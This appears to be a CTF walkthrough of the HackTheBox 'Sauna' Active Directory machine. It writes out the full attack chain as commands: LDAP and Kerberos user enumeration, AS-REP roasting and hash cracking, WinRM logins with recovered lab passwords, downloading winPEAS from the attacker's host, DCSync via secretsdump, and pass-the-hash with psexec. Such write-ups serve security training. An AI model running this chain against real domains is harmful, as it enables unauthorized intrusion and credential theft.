---
title: "Sauna HackTheBox Writeup: LDAP Enumeration and AS-REP Roasting"
description: >-
  Sauna HackTheBox Easy Windows machine writeup covering Information Leakage,
  LDAP Enumeration, Kerberos User Enumeration - Kerbrute, AS-REP Roasting Attack
  (GetNPUsers), with practical enumeration, exp
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - sauna
  - information-leakage
  - ldap-enumeration
  - kerberos-user-enumeration-kerbrute
  - as-rep-roasting-attack-getnpusers
  - cracking-hashes
  - system-enumeration-winpeas
  - autologon-credentials
  - bloodhound-sharphound-ps1
  - penetration-testing
  - privilege-escalation
---

# Sauna

{% embed url="https://app.hackthebox.com/machines/229" %}

{% hint style="warning" %}
**Skills**:

* Information Leakage
* LDAP Enumeration
* Kerberos User Enumeration - Kerbrute
* AS-REP Roasting Attack (GetNPUsers)
* Cracking Hashes
* System Enumeration - WinPEAS
* AutoLogon Credentials
* BloodHound - SharpHound.ps1
* DCSync Attack - Secretsdump (Privilege Escalation)
* Pass-the-Hash
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1585).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2107).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.175 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1586).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:**/ Using the extractport function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1587).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap :**/ Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49668,49675,49676,49677,49736,49802 10.10.10.175 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1588).png" alt=""><figcaption></figcaption></figure>

## **List and exploitation:**

### **SMB Reconnaissance:**

Using CrackMapExec to identify the operating system

```bash
crackmapexec smb 10.10.10.175
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1589).png" alt=""><figcaption></figcaption></figure></div>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file.<br>

<figure><img src="../../../.gitbook/assets/image (1590).png" alt=""><figcaption></figcaption></figure>

#### Exploring SMB sharing on the network to identify shared resources but no results.

```bash
crackmapexec smb 10.10.10.175 --shares
```

<figure><img src="../../../.gitbook/assets/image (1591).png" alt=""><figcaption></figcaption></figure>

```bash
smbmap -H 10.10.10.175 -u 'null'
```

<figure><img src="../../../.gitbook/assets/image (1592).png" alt=""><figcaption></figcaption></figure>

```bash
smbclient -L 10.10.10.175 -N
```

<figure><img src="../../../.gitbook/assets/image (1593).png" alt=""><figcaption></figcaption></figure>

### **RPC Reconnaissance:**

Use of rpcclient to interact with CPP services and collect resource information

```bash
rpcclient -U "" 10.10.10.175 -N
enumdomusers
```

<figure><img src="../../../.gitbook/assets/image (1594).png" alt=""><figcaption></figcaption></figure>

### **LDAP Reconnaissance:**

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-ldap#ldapsearch" %}

#### Analysis of LDAP information for details on domain structure and users.

```bash
ldapsearch -x -H ldap://10.10.10.175 -s base namingcontexts
```

<figure><img src="../../../.gitbook/assets/image (1595).png" alt=""><figcaption></figcaption></figure>

**Analysis of LDAP Information**

Analysis of details on the structure of the domain and users.

```bash
ldapsearch -x -H ldap://10.10.10.175 -b 'DC=EGOTISTICAL-BANK,DC=LOCAL
```

**LDAP user filtering**

Filter to obtain only LDAP users.

```bash
ldapsearch -x -H ldap://10.10.10.175 -b 'DC=EGOTISTICAL-BANK,DC=LOCAL' | grep "dn: CN=" | sed 's/dn: CN=//;s/,DC=EGOTISTICAL-BANK,DC=LOCAL//'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1596).png" alt=""><figcaption></figcaption></figure></div>

### List of Users:

<figure><img src="../../../.gitbook/assets/image (1597).png" alt=""><figcaption></figcaption></figure>

#### Create a `users.txt` file containing potential user names.

```
hugosmith
h.smith 
hugo.smith
hsmith

fergussmith
f.smith 
fergus.smith 
fsmith

hugobear
h.bear
hugo.bear
hbear

stevenkerb
s.kerb
steven.kerb
skerb

shauncoins
s.coins
shaun.coins
scoins

bowietaylor
b.taylor
bowie.taylor
btaylor

sophiedriver
s.driver
sophie.driver
sdriver
```

### **List of Users via Kerberos**

Using `kerbrute` to list valid users.

```bash
./kerbrute userenum -d egotistical-bank.local --dc 10.10.10.175 users.txt
```

<figure><img src="../../../.gitbook/assets/image (1600).png" alt=""><figcaption></figcaption></figure>

### **List of Users via Impacket**

Using `impacket-GetNPUsers` to list valid users without passwords.

```bash
impacket-GetNPUsers egotistical-bank.local/ -no-pass -usersfile users.txt
```

<figure><img src="../../../.gitbook/assets/image (1601).png" alt=""><figcaption></figcaption></figure>

### Attaque par Force Brute:

Using John to crack the recovered hash.

<pre class="language-bash"><code class="lang-bash"><strong>john --wordlist=/usr/share/wordlists/rockyou.txt hash
</strong></code></pre>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1602).png" alt=""><figcaption></figcaption></figure></div>

#### Connection and Remote Control

Using WinRM to connect remotely.

```bash
crackmapexec smb 10.10.10.175 -u 'fsmith' -p 'Thestrokes23'
```

#### It works, but without the pwned mark it is not possible to connect through WinRM.

<figure><img src="../../../.gitbook/assets/image (1603).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1604).png" alt=""><figcaption></figcaption></figure>

In this example, connection is possible because the user fsmith is a member of the /\*Remote Management Users group

```bash
crackmapexec winrm 10.10.10.175 -u 'fsmith' -p 'Thestrokes23'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1605).png" alt=""><figcaption></figcaption></figure></div>

#### **Login with Evil-WinRM**

Using Evil-WinRM for an interactive connection via WinRM.

```bash
evil-winrm -i 10.10.10.175 -u 'fsmith' -p 'Thestrokes23'
```

<figure><img src="../../../.gitbook/assets/image (1584).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

#### **Special Privileges Check:**

Using `whoami /priv` to check special privileges.

<figure><img src="../../../.gitbook/assets/image (2108).png" alt=""><figcaption></figcaption></figure>

#### **Search for New Users**

Using `net user` to search for new users.

<figure><img src="../../../.gitbook/assets/image (2109).png" alt=""><figcaption></figcaption></figure>

**Credentials search for user "svc/ loanmgr"**

### **Recognition with** winPEAS.exe

{% embed url="https://github.com/carlospolop/PEASS-ng/releases/tag/20220717" %}

Download and run winPEAS recognition tool

```bash
Invoke-WebRequest -Uri "http://10.10.14.4:445/winPEASx64.exe" -OutFile "winPEAS.exe"
./winPEAS.exe
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2110).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (2111).png" alt=""><figcaption></figcaption></figure>

### Validation of IDs found with crackmapexec:

Automatic login credentials for user `svc_loanmgr` have been found, with password

<figure><img src="../../../.gitbook/assets/image (2112).png" alt=""><figcaption></figcaption></figure>

#### Using crackmapexec to validate that the password is correct.

```bash
crackmapexec winrm 10.10.10.175 -u 'svc_loanmgr' -p 'Moneymakestheworldgoround!'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2115).png" alt=""><figcaption></figcaption></figure></div>

### Connection with "svc/ loanmgr" IDs:

```bash
evil-winrm -i 10.10.10.175 -u 'svc_loanmgr' -p 'Moneymakestheworldgoround!'
```

<figure><img src="../../../.gitbook/assets/image (2116).png" alt=""><figcaption></figcaption></figure>

## List of the Domain with Bloodhound:

<details>

<summary>Installation Bloodhound:</summary>

```bash
apt install neo4j bloodhound
neo4j console &> /dev/null & disown
lsof -i:7474
```

#### Connection to Bloodhound with neo4j:neo4j credentials.

<img src="../../../.gitbook/assets/image (2117).png" alt="" data-size="original">

#### Launching BloodHound.

```bash
bloodhound &> /dev/null & disown
```

<img src="../../../.gitbook/assets/image (2118).png" alt="" data-size="original">

</details>

### Collect information with SharpHound.ps1

{% embed url="https://github.com/puckiestyle/powershell/blob/master/SharpHound.ps1" %}

<figure><img src="../../../.gitbook/assets/image (2119).png" alt=""><figcaption></figcaption></figure>

### Transfer of collected data to Linux and import into Bloodhound

#### Create a.zip file with the results of the collection.

```bash
Import-Module ./sharhound.ps1
Invoke-BloodHound -CollectionMethod All
```

#### Download the zip file from Windows machine to Linux.

```powershell
download PS C:/windows/temp/privesc/file.zip file.zip
```

#### Import zip file to Bloodhound.

<figure><img src="../../../.gitbook/assets/image (1578).png" alt=""><figcaption></figcaption></figure>

### Analysis and operation:

#### Filter for the shortest path to administration

<figure><img src="../../../.gitbook/assets/image (1579).png" alt=""><figcaption></figcaption></figure>

#### The tool indicates the possibility of performing a DCsync attack.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1580).png" alt=""><figcaption></figcaption></figure></div>

## Vulnerability DCSync Attack:

{% embed url="https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/dcsync" %}

#### Using secretsdump to get the NT hash from the administrator user.

```bash
impacket-secretsdump EGOTISTICAL-BANK.LOCAL/svc_loanmgr@10.10.10.175
```

<figure><img src="../../../.gitbook/assets/image (1581).png" alt=""><figcaption></figcaption></figure>

#### Using psexec to run a cmd as an administrator using the NT hash.

```bash
impacket-psexec EGOTISTICAL-BANK.LOCAL/Administrator@10.10.10.175 cmd.exe -hashes :823452073d75b9d1cf70ebdf86c7f98e
```

<figure><img src="../../../.gitbook/assets/image (1582).png" alt=""><figcaption></figcaption></figure>

### Final Flag :)

<figure><img src="../../../.gitbook/assets/image (1583).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1412).png" alt="" width="563"><figcaption></figcaption></figure>
